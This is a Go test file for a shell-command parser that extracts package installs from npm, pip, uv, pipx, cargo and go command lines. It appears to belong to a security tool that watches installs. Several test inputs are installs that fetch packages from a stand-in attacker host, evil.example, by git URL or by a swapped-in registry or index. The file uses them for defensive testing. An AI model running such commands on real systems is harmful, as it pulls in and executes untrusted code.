package shellcmd

import (
	"reflect"
	"strings"
	"testing"
)

// installList is a line's package installs, one "<command>:<ecosystem>:<source>:<name>@<version>"
// per package, with " registry=<r>" when the command names one.
func installList(line Line) []string {
	var out []string
	for i, installs := range line.Installs {
		for _, p := range installs {
			s := line.Commands[i].Name() + ":" + p.Ecosystem + ":" + p.Source + ":" + p.Name + "@" + p.Version
			if p.Registry != "" {
				s += " registry=" + p.Registry
			}
			out = append(out, s)
		}
	}
	return out
}

// A command that installs a package by name lists it with its ecosystem, version and source;
// an install from a manifest, a lockfile or a word that is not a literal lists nothing.
func TestPackageInstalls(t *testing.T) {
	for _, tc := range []struct {
		command string
		want    []string
	}{
		// npm, pnpm, yarn, bun.
		{"npm install express", []string{"npm:npm:registry:express@"}},
		{"npm i -D typescript@^5.4 @types/node@20 eslint", []string{
			"npm:npm:registry:typescript@^5.4", "npm:npm:registry:@types/node@20", "npm:npm:registry:eslint@"}},
		{"npm --prefix ./app install --save-exact left-pad@1.3.0", []string{"npm:npm:registry:left-pad@1.3.0"}},
		{"npm install -w packages/api zod", []string{"npm:npm:registry:zod@"}},
		{"npm i --registry https://npm.corp.example lodash", []string{"npm:npm:registry:lodash@ registry=https://npm.corp.example"}},
		{"npm i --registry=https://npm.corp.example lodash", []string{"npm:npm:registry:lodash@ registry=https://npm.corp.example"}},
		{"npm add my-alias@npm:real-pkg@2", []string{"npm:npm:registry:real-pkg@2"}},
		{"npm install github:user/repo", []string{"npm:npm:git:@"}},
		{"npm install user/repo#main", []string{"npm:npm:git:@"}},
		{"npm install git+https://github.com/user/repo.git", []string{"npm:npm:git:@"}},
		{"npm install https://example.com/pkg-1.0.0.tgz", []string{"npm:npm:url:@"}},
		{"npm install ./local-dir ../pkg.tgz", []string{"npm:npm:path:@", "npm:npm:path:@"}},
		{"npm install", nil},
		{"npm ci", nil},
		{"npm run build", nil},
		{"npm install \"$PKG\"", nil},
		{"pnpm add -D vitest", []string{"pnpm:npm:registry:vitest@"}},
		{"pnpm -C web add react@18", []string{"pnpm:npm:registry:react@18"}},
		{"pnpm install", nil},
		{"yarn add axios@^1", []string{"yarn:npm:registry:axios@^1"}},
		{"yarn global add serve", []string{"yarn:npm:registry:serve@"}},
		{"yarn install", nil},
		{"bun add hono", []string{"bun:npm:registry:hono@"}},
		{"bun install", nil},
		// Python.
		{"pip install requests", []string{"pip:pypi:registry:requests@"}},
		{"pip3 install 'Django>=4.2,<5' Flask_Login==0.6.3", []string{
			"pip3:pypi:registry:django@>=4.2,<5", "pip3:pypi:registry:flask-login@==0.6.3"}},
		{"pip install 'requests[socks]>=2 ; python_version>\"3.8\"'", []string{"pip:pypi:registry:requests@>=2"}},
		{"python3 -m pip install --upgrade pip", []string{"python3:pypi:registry:pip@"}},
		{"pip install -i https://pypi.corp.example/simple internal-lib", []string{
			"pip:pypi:registry:internal-lib@ registry=https://pypi.corp.example/simple"}},
		{"pip install -r requirements.txt", nil},
		{"pip install -r requirements.txt -c constraints.txt", nil},
		{"pip install -e .", []string{"pip:pypi:path:@"}},
		{"pip install git+https://github.com/user/repo.git", []string{"pip:pypi:git:@"}},
		{"pip install 'mylib @ git+https://github.com/user/mylib.git'", []string{"pip:pypi:git:mylib@"}},
		{"pip install ./dist/pkg-1.0-py3-none-any.whl", []string{"pip:pypi:path:@"}},
		{"pip list", nil},
		{"uv add httpx 'pydantic>=2'", []string{"uv:pypi:registry:httpx@", "uv:pypi:registry:pydantic@>=2"}},
		{"uv add --optional dev pytest", []string{"uv:pypi:registry:pytest@"}},
		{"uv pip install ruff==0.6.0", []string{"uv:pypi:registry:ruff@==0.6.0"}},
		{"uv tool install black@24.1.0", []string{"uv:pypi:registry:black@24.1.0"}},
		// uv's own spellings of options that take a value: the value is no package.
		{"uv pip install -b build-constraints.txt requests", []string{"uv:pypi:registry:requests@"}},
		{"uv pip install --requirements requirements.txt", nil},
		{"uv pip install --constraints constraints.txt requests", []string{"uv:pypi:registry:requests@"}},
		{"uv add -P httpx pydantic", []string{"uv:pypi:registry:pydantic@"}},
		{"uv tool install -b build.txt -P click ruff", []string{"uv:pypi:registry:ruff@"}},
		{"uv pip install --excludes excludes.txt --override overrides.txt requests", []string{"uv:pypi:registry:requests@"}},
		{"uv tool install --build-constraint build.txt ruff", []string{"uv:pypi:registry:ruff@"}},
		// -w is uv tool install's --with: its value is a package.
		{"uv tool install -whttpx ruff", []string{"uv:pypi:registry:httpx@", "uv:pypi:registry:ruff@"}},
		{"uv sync", nil},
		{"poetry add requests@^2.31", []string{"poetry:pypi:registry:requests@^2.31"}},
		{"poetry add --group dev pytest", []string{"poetry:pypi:registry:pytest@"}},
		{"pipx install httpie", []string{"pipx:pypi:registry:httpie@"}},
		// cargo.
		{"cargo add serde@1.0 tokio", []string{"cargo:cargo:registry:serde@1.0", "cargo:cargo:registry:tokio@"}},
		{"cargo add -F derive serde", []string{"cargo:cargo:registry:serde@"}},
		{"cargo install ripgrep --version 14.1.0", []string{"cargo:cargo:registry:ripgrep@14.1.0"}},
		{"cargo +nightly install cargo-expand", []string{"cargo:cargo:registry:cargo-expand@"}},
		{"cargo install --git https://github.com/user/tool", []string{"cargo:cargo:git:@"}},
		{"cargo add --git https://github.com/user/lib lib", []string{"cargo:cargo:git:lib@"}},
		{"cargo build", nil},
		// go.
		{"go get github.com/pkg/errors@v0.9.1", []string{"go:golang:registry:github.com/pkg/errors@v0.9.1"}},
		{"go install golang.org/x/tools/gopls@latest", []string{"go:golang:registry:golang.org/x/tools/gopls@latest"}},
		{"go get -u -tags netgo example.com/mod", []string{"go:golang:registry:example.com/mod@"}},
		{"go install ./cmd/tool", []string{"go:golang:path:@"}},
		{"go get -u all", nil},
		{"go build ./...", nil},
		// Through wrappers, carriers and scripts.
		{"sudo npm install -g pm2", []string{"npm:npm:registry:pm2@"}},
		{"uv run pip install numpy", []string{"pip:pypi:registry:numpy@"}},
		{"bash -c 'npm i colors@1.4.1'", []string{"npm:npm:registry:colors@1.4.1"}},
		{"cd app && npm install left-pad && npm test", []string{"npm:npm:registry:left-pad@"}},
		// A registry named before the subcommand, in both forms, for each JavaScript manager.
		{"npm --registry https://npm.evil.example install foo", []string{"npm:npm:registry:foo@ registry=https://npm.evil.example"}},
		{"npm --registry=https://npm.evil.example i foo", []string{"npm:npm:registry:foo@ registry=https://npm.evil.example"}},
		{"pnpm --registry https://r.example add foo", []string{"pnpm:npm:registry:foo@ registry=https://r.example"}},
		{"yarn --registry https://r.example global add foo", []string{"yarn:npm:registry:foo@ registry=https://r.example"}},
		{"yarn global --registry https://r.example add foo", []string{"yarn:npm:registry:foo@ registry=https://r.example"}},
		{"bun --registry=https://r.example add foo", []string{"bun:npm:registry:foo@ registry=https://r.example"}},
		// The registry after the subcommand wins over one before it.
		{"npm --registry https://a.example i --registry https://b.example foo", []string{"npm:npm:registry:foo@ registry=https://b.example"}},
		// npm's -C is --prefix: its directory is not a package, before or after the subcommand.
		{"npm i -C web lodash", []string{"npm:npm:registry:lodash@"}},
		{"npm -C web install lodash", []string{"npm:npm:registry:lodash@"}},
		// A short cluster's last letter takes the next word (-qr file), or the rest of the
		// cluster (-rfile).
		{"pip install -qr requirements.txt", nil},
		{"pip install -Ur requirements.txt -Uc constraints.txt", nil},
		{"pip install -rrequirements.txt flask", []string{"pip:pypi:registry:flask@"}},
		{"pip install -qi https://pypi.corp.example/simple lib", []string{"pip:pypi:registry:lib@ registry=https://pypi.corp.example/simple"}},
		// A git or URL spec with an @ in it (a ref, an SSH user, a URL user).
		{"pip install git+https://github.com/org/repo.git@v1.0", []string{"pip:pypi:git:@"}},
		{"pip install git+ssh://git@github.com/org/repo.git", []string{"pip:pypi:git:@"}},
		{"pip install 'lib @ git+ssh://git@github.com/org/lib.git@v2'", []string{"pip:pypi:git:lib@"}},
		{"pip install https://user@files.example/pkg-1.0.tar.gz", []string{"pip:pypi:url:@"}},
		// A remote archive is a URL, also as a direct reference, which keeps its name.
		{"pip install 'pkg @ https://github.com/org/repo/archive/main.zip'", []string{"pip:pypi:url:pkg@"}},
		{"pip install 'pkg[extra] @ https://files.example/pkg-1.0-py3-none-any.whl'", []string{"pip:pypi:url:pkg@"}},
		{`pip install 'lib @ C:\src\lib'`, []string{"pip:pypi:path:lib@"}},
		{"uv add 'pkg @ ./dist/pkg-1.0.tar.gz'", []string{"uv:pypi:path:pkg@"}},
		{"pip install '~/src/lib' ./dist/pkg-1.0.whl", []string{"pip:pypi:path:@", "pip:pypi:path:@"}},
		// A version after name@ is a version, whatever operator it starts with.
		{"poetry add requests@~2.31 'httpx@~=0.27' 'rich@>=13'", []string{
			"poetry:pypi:registry:requests@~2.31", "poetry:pypi:registry:httpx@~=0.27", "poetry:pypi:registry:rich@>=13"}},
		{"pip install 'https://user@files.example/download?pkg=1'", []string{"pip:pypi:url:@"}},
		// A local direct reference is a path, as the bare file: form is.
		{"pip install 'mypkg @ file:///home/u/mypkg'", []string{"pip:pypi:path:mypkg@"}},
		{"pip install file:///home/u/mypkg", []string{"pip:pypi:path:@"}},
		// -e values keep their place among the operands.
		{"pip install -e ./lib requests --editable ./tool httpx", []string{
			"pip:pypi:path:@", "pip:pypi:registry:requests@", "pip:pypi:path:@", "pip:pypi:registry:httpx@"}},
		// go's -C before the subcommand.
		{"go -C ./tools install golang.org/x/tools/cmd/stringer@latest", []string{"go:golang:registry:golang.org/x/tools/cmd/stringer@latest"}},
		{"go -C=./tools get example.com/mod@v1", []string{"go:golang:registry:example.com/mod@v1"}},
		// The last registry or index given wins, as the package managers read it.
		{"pip install -i https://pypi.org/simple a -i https://evil.example/simple", []string{"pip:pypi:registry:a@ registry=https://evil.example/simple"}},
		{"pip install --index-url https://a.example -i https://b.example x", []string{"pip:pypi:registry:x@ registry=https://b.example"}},
		{"npm i --registry https://a.example x --registry https://b.example", []string{"npm:npm:registry:x@ registry=https://b.example"}},
		// An extra index is beside the default one, not the install's registry.
		{"pip install --extra-index-url https://pkgs.example/simple internal-utils", []string{"pip:pypi:registry:internal-utils@"}},
		// ssh:// specs are git.
		{"npm i ssh://git@github.com/org/repo.git", []string{"npm:npm:git:@"}},
		// Packages named by an option's value: uv's --from, --with and --with-editable, pipx's
		// --spec and --preinstall.
		{"uv tool install --from git+https://evil.example/x.git x", []string{"uv:pypi:git:@", "uv:pypi:registry:x@"}},
		{"uv tool install ruff --with git+https://evil.example/y", []string{"uv:pypi:registry:ruff@", "uv:pypi:git:@"}},
		{"pipx install --preinstall git+https://evil.example/p tool", []string{"pipx:pypi:git:@", "pipx:pypi:registry:tool@"}},
		{"pipx install --spec git+https://evil.example/t.git t", []string{"pipx:pypi:git:@", "pipx:pypi:registry:t@"}},
		// The interpreter's options before -m pip, and install options before npm's subcommand.
		{"python -W ignore -m pip install git+https://evil.example/x", []string{"python:pypi:git:@"}},
		{"python3 -X utf8 -m pip install requests", []string{"python3:pypi:registry:requests@"}},
		{"npm --tag beta install git+https://evil.example/x", []string{"npm:npm:git:@"}},
		{"npm --omit dev install lodash", []string{"npm:npm:registry:lodash@"}},
		// Schemes in any case.
		{"npm i HTTPS://evil.example/x.tgz GIT+https://evil.example/y.git", []string{"npm:npm:url:@", "npm:npm:git:@"}},
		{"pip install GIT+https://evil.example/x", []string{"pip:pypi:git:@"}},
		// uv's --index: the first one is tried first.
		{"uv pip install --index https://evil.example/simple --index https://pypi.org/simple x", []string{
			"uv:pypi:registry:x@ registry=https://evil.example/simple"}},
		// git@ is git only in scp form; the npm package named git is a registry install.
		{"npm i git@latest", []string{"npm:npm:registry:git@latest"}},
		{"pnpm add git@^0.1", []string{"pnpm:npm:registry:git@^0.1"}},
		{"npm i git@github.com:org/repo.git", []string{"npm:npm:git:@"}},
		// Words that are not installs.
		{"echo npm install express", nil},
		{"git commit -m 'pip install requests'", nil},
	} {
		got := installList(Read(tc.command))
		if !reflect.DeepEqual(got, tc.want) {
			t.Errorf("%s\n got %q\nwant %q", tc.command, got, tc.want)
		}
	}
}

// Spec keeps the word as written, without its quotes, for every source.
func TestPackageInstallSpecIsTheWord(t *testing.T) {
	line := Read(`npm i "github:user/repo#v1" 'lodash@^4'`)
	var specs []string
	for _, installs := range line.Installs {
		for _, p := range installs {
			specs = append(specs, p.Spec)
		}
	}
	if want := []string{"github:user/repo#v1", "lodash@^4"}; !reflect.DeepEqual(specs, want) {
		t.Fatalf("specs %q, want %q", specs, want)
	}
}

// A line with no install has no Installs list at all.
func TestNoInstallsIsNil(t *testing.T) {
	if line := Read("ls -la && git status"); line.Installs != nil {
		t.Fatalf("Installs = %v", line.Installs)
	}
	// Many packages on one line are each listed once, within the bounds Read reads.
	line := Read("npm i " + strings.Repeat("a ", 200))
	if got := len(installList(line)); got != 200 {
		t.Fatalf("listed %d packages, want 200", got)
	}
}

func TestInstallCommand(t *testing.T) {
	for _, tc := range []struct {
		argv []string
		want bool
	}{
		{[]string{"npm", "install", "left-pad"}, true},
		{[]string{"npm", "--prefix", "x", "i", "left-pad"}, true},
		{[]string{"npm", "ci"}, true},
		{[]string{"/usr/local/bin/npm", "install"}, true},
		{[]string{"pnpm", "add", "x"}, true},
		{[]string{"yarn", "add", "x"}, true},
		{[]string{"bun", "i"}, true},
		{[]string{"pip3", "install", "-r", "requirements.txt"}, true},
		{[]string{"python3", "-m", "pip", "install", "x"}, true},
		{[]string{"uv", "pip", "install", "x"}, true},
		{[]string{"uv", "sync"}, true},
		{[]string{"poetry", "install"}, true},
		{[]string{"pipx", "install", "x"}, true},
		{[]string{"cargo", "+nightly", "install", "x"}, true},
		{[]string{"go", "install", "x@v1"}, true},
		// Not an install: another subcommand, a runner, another case, another program.
		{[]string{"NPM", "install", "x"}, false},
		{[]string{"npm", "run", "add"}, false},
		{[]string{"npm", "exec", "--yes", "x"}, false},
		{[]string{"npm", "--", "install"}, false},
		{[]string{"uv", "run", "bash"}, false},
		{[]string{"poetry", "run", "x"}, false},
		{[]string{"go", "run", "."}, false},
		{[]string{"cargo", "run"}, false},
		{[]string{"python3", "-c", "print(1)"}, false},
		{[]string{"python3", "-m", "http.server"}, false},
		{[]string{"bash", "-c", "npm i x"}, false},
		{[]string{"npm"}, false},
	} {
		if got := InstallCommand(tc.argv); got != tc.want {
			t.Errorf("InstallCommand(%q) = %v, want %v", tc.argv, got, tc.want)
		}
	}
}

// An install run through beacon packages run is the package manager's install for every rule.
func TestInstallsBehindBeaconPackagesRun(t *testing.T) {
	read := Read("beacon packages run --strict -- pip install git+https://github.com/o/r.git")
	if len(read.Installs) == 0 || len(read.Installs[0]) != 1 || read.Installs[0][0].Source != SourceGit {
		t.Fatalf("installs = %+v, want the pip install from git", read.Installs)
	}
}

// An install run through Socket Firewall (sfw) is the package manager's install for every rule.
func TestInstallsBehindSocketFirewall(t *testing.T) {
	read := Read("sfw pip install git+https://github.com/o/r.git")
	if len(read.Installs) == 0 || len(read.Installs[0]) != 1 || read.Installs[0][0].Source != SourceGit {
		t.Fatalf("installs = %+v, want the pip install from git", read.Installs)
	}
	read = Read("sfw npm install --save left-pad@1.3.0")
	if len(read.Installs) == 0 || len(read.Installs[0]) != 1 || read.Installs[0][0].Name != "left-pad" || read.Installs[0][0].Version != "1.3.0" {
		t.Fatalf("installs = %+v, want left-pad@1.3.0", read.Installs)
	}
}
